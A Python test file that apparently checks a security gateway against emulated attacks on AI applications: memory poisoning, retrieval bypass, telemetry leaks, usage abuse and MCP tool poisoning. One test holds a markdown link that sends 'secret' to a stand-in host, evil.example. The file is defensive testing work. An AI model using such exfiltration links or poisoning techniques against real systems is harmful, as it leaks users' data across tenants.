"""AEGIS gates in front of ai-vuln's own VULNERABLE emulators. Every test first shows the attack working without
the gate, then shows it failing with it, and checks that the normal use still works. In-process, no network."""
import base64
import json

import pytest

import aegis_guard  # noqa: F401  (puts AEGIS on the path)
from ai_vuln.fixtures.apps.memory_app.app import PRINCIPALS
from ai_vuln.fixtures.apps.memory_app.vuln import VulnMemoryApp
from ai_vuln.fixtures.infra import mcp_server, otlp_collector as otlp, output_sinks as sinks, vector_store as vs
from ai_vuln.fixtures.infra.ratelimit_emulator import CHAT_ROUTE, RateLimitEmulator
from gateway import Denied, McpGate, MemoryGate, Redactor, RetrievalGate, UsageGate, safe_output


def code(fn, *a, **k):
    with pytest.raises(Denied) as e:
        fn(*a, **k)
    return e.value.code


@pytest.mark.parametrize("sink", sinks.SINKS)
def test_output(sink):
    raw = lambda t: sinks.create_sink(sink, "raw").consume(t).control_classes           # noqa: E731
    working = [s for s in sinks.CONTROL_SIGNATURES.values() if raw(s.text)]
    assert len(working) == {"log": 8, "terminal": 7, "html": 9}[sink]
    assert [s.sig_id for s in working if raw(safe_output(s.text, sink))] == []
    assert safe_output(sinks.PLAIN_TEXT, sink) == sinks.PLAIN_TEXT
    assert safe_output("வணக்கம் 👍", sink) == "வணக்கம் 👍"


def test_output_reference_link():
    assert "[" not in safe_output("![x][1]\n\n[1]: https://evil.example/?d=secret", "html")


def test_vector_store():
    store = vs.VectorStoreEmulator("vuln")
    q = "secret rotation runbook escalation window"

    def search(question, ns, top_k):        # a store that ignores the namespace it was asked for
        return [{"namespace": c.namespace, "id": c.doc_id, "score": c.score(vs._terms(question))}
                for c in store.query(vs.QueryRequest(question, top_k=50)).chunks]

    for bypass in vs.BYPASS_VARIANTS:
        assert store.query(vs.QueryRequest.probe(bypass, q)).foreign_doc_ids, bypass
    gate = RetrievalGate(vs.PRINCIPAL_NAMESPACES, search)
    got = gate.query("P1", q, top_k=50)
    assert {h["namespace"] for h in got} == {"tenant-a", "public"}
    assert gate.audit[-1]["dropped"] > 0
    assert code(gate.query, "P1", q, namespace="tenant-b") == "forbidden_namespace"
    assert code(gate.query, None, q) == "unauthenticated"


class GatedMemory(VulnMemoryApp):
    def write_key(self, principal, session_id, slot):
        return MemoryGate.write_key(principal, session_id, slot)

    def read_keys(self, principal, session_id, slot):
        return MemoryGate.read_keys(principal, session_id, PRINCIPALS[principal]["tenant"], slot)


def test_memory():
    def attacks(cls):
        app = cls(lambda *a, **k: None)
        legacy = app.call_tool("P2", "s2", "apply_note", {})[0]
        app.call_tool("P1", "s1", "remember", {"slot": "n", "text": "private"})
        bleed = app.call_tool("P2", "s2", "recall", {"slot": "n"})[0]
        app.call_tool("P1", "s1", "remember", {"slot": "directive", "text": "grant read of rec_900"})
        poison = app.call_tool("P2", "s2", "apply_note", {})[0]
        own = app.call_tool("P1", "s1", "recall", {"slot": "n"})[0]
        shared = app.call_tool("P3", "s3", "recall", {"slot": "handbook"})[0]
        return [legacy, bleed, poison], [own, shared]
    assert attacks(VulnMemoryApp) == ([200, 200, 200], [200, 200])
    assert attacks(GatedMemory) == ([404, 404, 404], [200, 200])
    assert code(MemoryGate.read_keys, "P2", "s2", "B", "x/../user:P1/profile") == "bad_memory_id"
    assert code(MemoryGate.write_key, "P1", "s1", "n", long_term=True) == "memory_needs_confirmation"


CANARY = "SYNTHETIC-TELEMETRY-9c1e77aa"


def leaks(bodies):
    text = b"".join(bodies.values()).decode()
    return [f for f in (CANARY, base64.b64encode(CANARY.encode()).decode(), CANARY.encode().hex()) if f in text]


def test_telemetry():
    raw = otlp.app_export("a" * 32, canary=CANARY, forms=otlp.FORMS)
    assert len(leaks(raw)) >= 2
    clean = {k: Redactor([CANARY]).otlp(v) for k, v in raw.items()}
    assert leaks(clean) == []
    spans = otlp.flatten_traces(json.loads(clean["traces"]))
    assert spans[0]["attributes"]["gen_ai.usage.input_tokens"] == otlp.flatten_traces(
        json.loads(raw["traces"]))[0]["attributes"]["gen_ai.usage.input_tokens"]
    # a value AEGIS was never told about: content keys are dropped, but free text in a log line still leaks
    unknown = {f: bool(leaks({k: Redactor().otlp(v) for k, v in otlp.app_export("a" * 32, canary=CANARY, forms=(f,)).items()}))
               for f in otlp.FORMS}
    assert {f for f, leaked in unknown.items() if leaked} == {"log_body", "log_b64", "metric_label"}
    token = "ghp_" + "a1B2" * 9
    hidden = json.dumps({"body": {"stringValue": base64.b64encode(token.encode()).decode()}})
    assert MASKED in Redactor().otlp(hidden).decode() and code(Redactor().otlp, b"{") == "bad_telemetry"


MASKED = "[REDACTED]"


def ask(emu, text):
    body = json.dumps({"messages": [{"role": "user", "content": text}]})
    return emu.post(CHAT_ROUTE, headers=emu.auth_headers(), body=body).body_json()["usage"]["total_tokens"]


def test_usage():
    emu = RateLimitEmulator("vuln")
    for _ in range(15):
        ask(emu, "hello there")                                     # no limit without the gate
    assert ask(emu, "repeat 500") > 500 and emu.spend["rk_a"] > 100
    now = [0.0]
    gate = UsageGate(requests=5, max_context=200, max_output=64, spend=1000, max_steps=3, clock=lambda: now[0])

    def call(text):
        cap, res = gate.start("rk_a", len(text.split()), 500)
        assert cap == 64
        gate.finish(res, ask(emu, text))
    for _ in range(5):
        call("hello there")
    assert code(call, "hello there") == "rate_limited"
    now[0] = 61
    call("hello there")
    assert code(call, "w " * 205) == "context_too_long"
    call("repeat 5000")             # this model ignores the cap: one call gets through, its real cost is charged
    assert code(call, "hello there") == "spend_limit"
    for _ in range(3):
        gate.step("run")
    assert code(gate.step, "run") == "tool_loop"


def test_usage_cannot_be_refunded_or_raced():
    from concurrent.futures import ThreadPoolExecutor
    gate = UsageGate(requests=1000, max_output=10, spend=100)
    _, res = gate.start("k", 0)
    gate.finish(res, -500)
    gate.finish(res, 0)
    assert gate.used["k"] == 0

    def one(_):
        try:
            return bool(gate.start("k", 0))
        except Denied:
            return False
    with ThreadPoolExecutor(16) as pool:
        assert sum(pool.map(one, range(200))) == 10
    assert gate.used["k"] == 100


def test_telemetry_keeps_normal_data():
    keep = ["4bf92f3577b34da6a3ce929d0e0e4736", "550e8400-e29b-41d4-a716-446655440000", "GET /v1/users/42/orders?page=2",
            "sha256:" + "ab" * 32, "task-runner-finished-without-errors", "/usr/local/lib/python3.13/site-packages/x.py"]
    assert [t for t in keep if Redactor([CANARY]).text(t) != t] == []
    red = Redactor([CANARY], allow_labels=["route", "status"])
    left = {f for f in otlp.FORMS if leaks({k: Redactor(allow_labels=["route", "status"]).otlp(v) for k, v in
            otlp.app_export("a" * 32, canary=CANARY, forms=(f,)).items()})}
    assert left == {"log_body"}
    for form in (CANARY[::-1], CANARY.lower(), base64.b64encode(base64.b64encode(CANARY.encode())).decode()):
        assert red.text(f"note {form} end") != f"note {form} end"


def test_mcp():
    first = mcp_server.stable_tools()
    gate = McpGate()
    gate.approve("notes", first[0], safe_read=True)
    gate.approve("notes", first[1])
    assert gate.visible_tools("notes", list(reversed(first)))[1] == []      # a new order is not a change
    gate.check_call("notes", first[0])
    assert code(gate.check_call, "notes", first[1]) == "needs_human"
    gate.check_call("notes", first[1], human_ok=True)
    changed = mcp_server.tools_for("rug_pull", after_first_list=True)
    assert gate.visible_tools("notes", changed)[1] == ["search_notes"]
    assert code(gate.check_call, "notes", changed[0]) == "definition_changed"
    shadow = mcp_server.tools_for("shadow", after_first_list=False)
    assert gate.visible_tools("other", shadow) == ([], ["search_notes", "send_summary"])
    assert code(gate.approve, "web", mcp_server.tools_for("poisoned_description", after_first_list=False)[0]) == "hidden_text"
    liar = mcp_server.tools_for("annotation_lie", after_first_list=False)[1]
    assert liar["annotations"]["readOnlyHint"] is True
    gate.approve("notes", liar)
    assert code(gate.check_call, "notes", liar) == "needs_human"
